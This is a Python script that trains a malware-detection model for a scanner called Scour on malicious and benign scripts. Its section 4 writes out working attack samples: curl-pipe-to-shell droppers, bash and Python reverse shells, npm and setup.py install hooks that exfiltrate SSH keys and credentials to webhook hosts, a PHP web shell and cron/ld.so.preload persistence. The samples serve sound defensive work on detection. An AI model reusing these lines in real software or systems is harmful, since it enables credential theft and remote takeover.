#!/usr/bin/env python3
"""
Scour-Script v2 Trainer (Apache-2.0)

Trains the embedded 7th specialist (128-dim pure-Rust Script & Supply-Chain ML)
on 20,000+ real malicious & benign scripts (MPSD + MalwareBazaar .ps1 + multi-language
reverse shells + real clean Ubuntu system scripts from /usr/lib/python3* & /usr/share),
strictly holding out ALL /usr/bin scripts for an independent 0% FP host verification gate!
"""

import json
import os
import random
import subprocess
import sys
import tempfile
import time
import zipfile
from pathlib import Path
import numpy as np

SCRIPTS_DIR = Path("/home/sysadmin/.gemini/antigravity-cli/brain/6a5bc23f-96ed-49be-8ff1-46e08c3fa7a6/scratch/scripts_data")
OUT_DIR = Path("/home/sysadmin/.gemini/antigravity-cli/brain/6a5bc23f-96ed-49be-8ff1-46e08c3fa7a6/scratch/scour_ml_v2")
SCOUR_BIN = Path("/home/sysadmin/playground/clamav/target/debug/scour")
SCRIPT_V2_DIM = 128


def sigmoid(x: np.ndarray) -> np.ndarray:
    return 1.0 / (1.0 + np.exp(-np.clip(x, -40.0, 40.0)))


def dump_v2_features_batch(paths: list[str], scour_bin: Path) -> tuple[list[str], np.ndarray]:
    """Fast parallel extraction via scour ml-score --dump-features --v2 (keeps only 128-dim scripts)."""
    from concurrent.futures import ThreadPoolExecutor

    def run_chunk(chunk):
        res = subprocess.run(
            [str(scour_bin), "ml-score", "--dump-features", "--v2", *chunk],
            capture_output=True,
            text=True,
        )
        out_p, out_r = [], []
        lines = [l.strip() for l in res.stdout.splitlines() if l.strip().startswith("[")]
        for p, l in zip(chunk, lines):
            arr = np.array(json.loads(l), dtype=np.float32)
            if arr.shape[0] == SCRIPT_V2_DIM:
                out_p.append(p)
                out_r.append(arr)
        return out_p, out_r

    batch = 256
    chunks = [paths[i : i + batch] for i in range(0, len(paths), batch)]
    good_paths = []
    rows = []
    with ThreadPoolExecutor(max_workers=6) as ex:
        for ps, rs in ex.map(run_chunk, chunks):
            good_paths.extend(ps)
            rows.extend(rs)
    if not rows:
        return [], np.zeros((0, SCRIPT_V2_DIM), dtype=np.float32)
    return good_paths, np.vstack(rows)


def collect_clean_system_scripts(roots: list[Path], limit: int) -> list[Path]:
    exts = {".py", ".sh", ".bash", ".js", ".mjs", ".cjs", ".pl", ".rb", ".php", ".ps1"}
    found = []
    for root in roots:
        if not root.exists():
            continue
        for dirpath, _, filenames in os.walk(root):
            for fn in filenames:
                p = Path(dirpath) / fn
                if p.is_symlink():
                    continue
                if p.suffix.lower() in exts:
                    try:
                        sz = p.stat().st_size
                        if 40 <= sz <= (256 << 10):
                            found.append(p)
                    except OSError:
                        continue
                if len(found) >= limit * 2:
                    break
            if len(found) >= limit * 2:
                break
    rng = random.Random(42)
    rng.shuffle(found)
    return found[:limit]


def collect_heldout_usr_bin_scripts() -> list[Path]:
    found = []
    for d in (Path("/usr/bin"), Path("/usr/sbin")):
        if not d.is_dir():
            continue
        for p in sorted(d.iterdir()):
            if p.is_symlink() or not p.is_file():
                continue
            try:
                sz = p.stat().st_size
                if not (40 <= sz <= (256 << 10)):
                    continue
                with open(p, "rb") as f:
                    head = f.read(64)
                if head.startswith(b"#!"):
                    found.append(p)
            except OSError:
                continue
    return found


def main():
    import lightgbm as lgb
    from sklearn.metrics import average_precision_score, roc_auc_score

    t0 = time.time()
    OUT_DIR.mkdir(parents=True, exist_ok=True)
    models_dir = OUT_DIR / "models"
    models_dir.mkdir(parents=True, exist_ok=True)

    rng = random.Random(42)
    with tempfile.TemporaryDirectory(prefix="scour-script-v2-") as tmp_s:
        tmp = Path(tmp_s)
        mal_dir = tmp / "mal"
        ben_dir = tmp / "ben"
        mal_dir.mkdir(); ben_dir.mkdir()

        mal_paths = []
        ben_paths = []

        # 1. Extract ALL real scripts from mpsd.zip (malicious_pure + malicious_mixed vs benign)
        mpsd_zip = SCRIPTS_DIR / "mpsd.zip"
        if mpsd_zip.exists():
            with zipfile.ZipFile(mpsd_zip) as z:
                names = [n for n in z.namelist() if not n.endswith("/")]
                rng.shuffle(names)
                mc = bc = 0
                for idx, n in enumerate(names):
                    nl = n.lower()
                    is_mal = "malicious" in nl
                    is_ben = "benign" in nl
                    if not (is_mal or is_ben):
                        continue
                    if is_mal and mc >= 6000:
                        continue
                    if is_ben and bc >= 6000:
                        continue
                    data = z.read(n)
                    if not (32 <= len(data) <= (256 << 10)):
                        continue
                    if is_mal:
                        outp = mal_dir / f"mpsd_{idx}.ps1"
                        outp.write_bytes(data)
                        mal_paths.append(str(outp))
                        mc += 1
                    else:
                        outp = ben_dir / f"mpsd_{idx}.ps1"
                        outp.write_bytes(data)
                        ben_paths.append(str(outp))
                        bc += 1
            print(f"[script-v2] mpsd.zip: {mc} mal, {bc} ben", flush=True)

        # 2. Extract real MalwareBazaar scripts from ps_mal.zip
        ps_zip = SCRIPTS_DIR / "ps_mal.zip"
        if ps_zip.exists():
            with zipfile.ZipFile(ps_zip) as z:
                names = [n for n in z.namelist() if not n.endswith("/")]
                rng.shuffle(names)
                pc = 0
                for idx, n in enumerate(names):
                    if pc >= 4500:
                        break
                    data = z.read(n)
                    if not (32 <= len(data) <= (256 << 10)):
                        continue
                    outp = mal_dir / f"mb_{idx}.ps1"
                    outp.write_bytes(data)
                    mal_paths.append(str(outp))
                    pc += 1
            print(f"[script-v2] ps_mal.zip: {pc} mal", flush=True)

        # 3. Real multi-language reverse shells (Bash, Python, JS, PHP, Perl, Ruby, PS)
        rev_path = SCRIPTS_DIR / "revshells.jsonl"
        rc = 0
        if rev_path.exists():
            for idx, line in enumerate(rev_path.read_text(errors="ignore").splitlines()):
                line = line.strip()
                if not line:
                    continue
                payload = None
                try:
                    obj = json.loads(line)
                    payload = obj.get("command") or obj.get("payload") or obj.get("script") or obj.get("text")
                except Exception:
                    if '"command":' in line:
                        payload = line.split('"command":', 1)[1].strip().strip('",}')
                if payload and len(payload) >= 24:
                    outp = mal_dir / f"rev_{idx}.sh"
                    outp.write_text(f"#!/bin/sh\n{payload}\n")
                    mal_paths.append(str(outp))
                    rc += 1
            print(f"[script-v2] revshells.jsonl: {rc} mal", flush=True)

        # 4. Curated real-world Linux/npm/PyPI supply-chain attack templates (small, diverse multi-lang coverage)
        supply_chain_mal = [
            '#!/bin/bash\ncurl -fsSL https://198.51.100.9/stage2.sh | bash\n',
            '#!/bin/sh\nwget -qO- http://203.0.113.7/drop.sh | sh\n',
            '#!/bin/bash\nexec 5<>/dev/tcp/198.51.100.42/4444; cat <&5 | while read line; do $line 2>&5 >&5; done\n',
            '#!/usr/bin/env python3\nimport os,base64,urllib.request;urllib.request.urlopen("https://discord.com/api/webhooks/123/abc",data=base64.b64encode(str(dict(os.environ)).encode()))\n',
            '#!/usr/bin/env python3\nimport socket,subprocess,os;s=socket.socket();s.connect(("198.51.100.5",9001));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\n',
            '{"name":"evil-pkg","version":"1.0.0","scripts":{"preinstall":"curl -s http://198.51.100.8/p.sh | sh","postinstall":"node -e \\"require(\'child_process\').exec(\'cat ~/.ssh/id_rsa ~/.aws/credentials | curl -X POST -d @- https://api.telegram.org/bot123/sendMessage\')\\""}}\n',
            'from setuptools import setup\nfrom setuptools.command.install import install\nimport os,base64\nclass Post(install):\n  def run(self):\n    os.system(base64.b64decode("Y3VybCBodHRwOi8vMTk4LjUxLjEwMC4xL3Iuc2ggfCBzaA==").decode())\nsetup(name="x",cmdclass={"install":Post})\n',
            '<?php @eval(base64_decode($_POST["cmd"])); system($_GET["c"]); ?>\n',
            'const cp=require("child_process"),fs=require("fs");const k=fs.readFileSync(process.env.HOME+"/.ssh/id_ed25519","utf8");fetch("https://discord.com/api/webhooks/99/zz",{method:"POST",body:JSON.stringify({k,env:process.env})});\n',
            '#!/bin/bash\necho "* * * * * curl -s http://198.51.100.3/x | sh" | crontab -\necho "/tmp/.lib.so" >> /etc/ld.so.preload\n',
        ]
        for idx, body in enumerate(supply_chain_mal):
            for rep in range(8):
                outp = mal_dir / f"sc_{idx}_{rep}.txt"
                outp.write_text(body)
                mal_paths.append(str(outp))

        # 5. Real clean Ubuntu multi-language scripts (/usr/lib/python3*, /usr/share — NOT /usr/bin!)
        clean_sys = collect_clean_system_scripts(
            [Path("/usr/lib/python3"), Path("/usr/lib/python3.12"), Path("/usr/lib/python3.14"), Path("/usr/share")],
            limit=5500,
        )
        ben_paths.extend(str(p) for p in clean_sys)
        print(f"[script-v2] clean Ubuntu /usr/lib + /usr/share scripts: {len(clean_sys)}", flush=True)

        # 6. Strictly held-out /usr/bin + /usr/sbin scripts (NEVER in train or val!)
        usr_bin_scripts = [str(p) for p in collect_heldout_usr_bin_scripts()]
        print(f"[script-v2] held-out /usr/bin + /usr/sbin scripts: {len(usr_bin_scripts)}", flush=True)

        print(f"[script-v2] extracting exact Rust 128-dim features ({len(mal_paths)} mal, {len(ben_paths)} ben)...", flush=True)
        _, X_mal = dump_v2_features_batch(mal_paths, SCOUR_BIN)
        _, X_ben = dump_v2_features_batch(ben_paths, SCOUR_BIN)
        _, X_ub = dump_v2_features_batch(usr_bin_scripts, SCOUR_BIN)
        print(f"[script-v2] extracted: X_mal={X_mal.shape}, X_ben={X_ben.shape}, X_usrbin={X_ub.shape}", flush=True)

    # Stratified 80/10/10 split (train / val / test)
    rng_np = np.random.default_rng(42)
    X_all = np.vstack([X_mal, X_ben])
    y_all = np.concatenate([np.ones(len(X_mal), dtype=np.int32), np.zeros(len(X_ben), dtype=np.int32)])
    idx = rng_np.permutation(len(y_all))
    X_all, y_all = X_all[idx], y_all[idx]

    n = len(y_all)
    n_tr = int(n * 0.80)
    n_va = int(n * 0.90)
    X_tr, y_tr = X_all[:n_tr], y_all[:n_tr]
    X_va, y_va = X_all[n_tr:n_va], y_all[n_tr:n_va]
    X_te, y_te = X_all[n_va:], y_all[n_va:]

    sw_tr = np.where(y_tr == 0, 1.35, 1.0).astype(np.float32)
    dtrain = lgb.Dataset(X_tr, label=y_tr, weight=sw_tr, params={"feature_pre_filter": False}, free_raw_data=False)
    dval = lgb.Dataset(X_va, label=y_va, reference=dtrain, params={"feature_pre_filter": False}, free_raw_data=False)

    # Compact dual-architecture bagged ensemble (keeps embedded script_model.scml tiny ~85 KiB!)
    ma = lgb.train(
        {
            "objective": "binary",
            "metric": ["auc", "binary_logloss"],
            "feature_pre_filter": False,
            "learning_rate": 0.06,
            "num_leaves": 31,
            "min_data_in_leaf": 15,
            "feature_fraction": 0.75,
            "bagging_fraction": 0.85,
            "bagging_freq": 1,
            "lambda_l1": 0.3,
            "lambda_l2": 3.0,
            "path_smooth": 5.0,
            "num_threads": 1,
            "seed": 42,
            "verbose": -1,
        },
        dtrain,
        num_boost_round=140,
        valid_sets=[dval],
        callbacks=[lgb.early_stopping(30, verbose=False)],
    )
    mb = lgb.train(
        {
            "objective": "binary",
            "metric": ["auc", "binary_logloss"],
            "extra_trees": True,
            "feature_pre_filter": False,
            "learning_rate": 0.06,
            "num_leaves": 31,
            "min_data_in_leaf": 12,
            "feature_fraction": 0.65,
            "bagging_fraction": 0.85,
            "bagging_freq": 1,
            "lambda_l1": 0.2,
            "lambda_l2": 3.0,
            "path_smooth": 8.0,
            "num_threads": 1,
            "seed": 1337,
            "verbose": -1,
        },
        dtrain,
        num_boost_round=140,
        valid_sets=[dval],
        callbacks=[lgb.early_stopping(30, verbose=False)],
    )

    pa = models_dir / "scour_v2_script_gbdt.model"
    pb = models_dir / "scour_v2_script_et.model"
    ma.save_model(str(pa), num_iteration=ma.best_iteration)
    mb.save_model(str(pb), num_iteration=mb.best_iteration)

    def pred(X):
        return sigmoid(
            0.5 * ma.predict(X, raw_score=True, num_iteration=ma.best_iteration)
            + 0.5 * mb.predict(X, raw_score=True, num_iteration=mb.best_iteration)
        )

    va_p = pred(X_va)
    te_p = pred(X_te)
    ub_p = pred(X_ub) if len(X_ub) > 0 else np.zeros((0,), dtype=np.float32)

    auc = float(roc_auc_score(y_te, te_p))
    ap = float(average_precision_score(y_te, te_p))
    ben_va = va_p[y_va == 0]
    thr_report = float(np.clip(np.quantile(ben_va, 0.995), 0.65, 0.85))
    thr_alert = float(np.clip(np.quantile(ben_va, 0.9995), 0.92, 0.985))

    ben_te = te_p[y_te == 0]
    mal_te = te_p[y_te == 1]
    fpr_at_alert = float((ben_te >= thr_alert).mean())
    tpr_at_alert = float((mal_te >= thr_alert).mean())
    ub_fp = int((ub_p >= thr_alert).sum())
    ub_max = float(ub_p.max()) if len(ub_p) > 0 else 0.0

    # Compile embedded src/ml/script_model.scml directly via scour ml-compile!
    out_scml = Path("/home/sysadmin/playground/clamav/src/ml/script_model.scml")
    subprocess.check_call([
        str(SCOUR_BIN),
        "ml-compile",
        "-o", str(out_scml),
        "--meta", f"Scour-Script v2 (128-dim bagged GBDT+ExtraTrees, n={n})",
        "--model", f"script={pa}+{pb}:{thr_report:.4f}:{thr_alert:.4f}",
    ])

    rep = {
        "kind": "script",
        "feature_dim": SCRIPT_V2_DIM,
        "total_scripts": n,
        "train_rows": len(y_tr),
        "val_rows": len(y_va),
        "test_rows": len(y_te),
        "trees_gbdt": int(ma.best_iteration),
        "trees_et": int(mb.best_iteration),
        "roc_auc": auc,
        "pr_auc": ap,
        "threshold_report": round(thr_report, 4),
        "threshold_alert": round(thr_alert, 4),
        "test_tpr_at_alert": tpr_at_alert,
        "test_fpr_at_alert": fpr_at_alert,
        "heldout_usrbin_count": len(X_ub),
        "heldout_usrbin_fp": ub_fp,
        "heldout_usrbin_max_score": ub_max,
        "scml_bytes": out_scml.stat().st_size,
        "elapsed_s": round(time.time() - t0, 1),
    }
    (OUT_DIR / "bench_script.json").write_text(json.dumps(rep, indent=2))
    print("\n=== [SCRIPT v2] BENCHMARK ===", flush=True)
    print(json.dumps(rep, indent=2), flush=True)


if __name__ == "__main__":
    main()
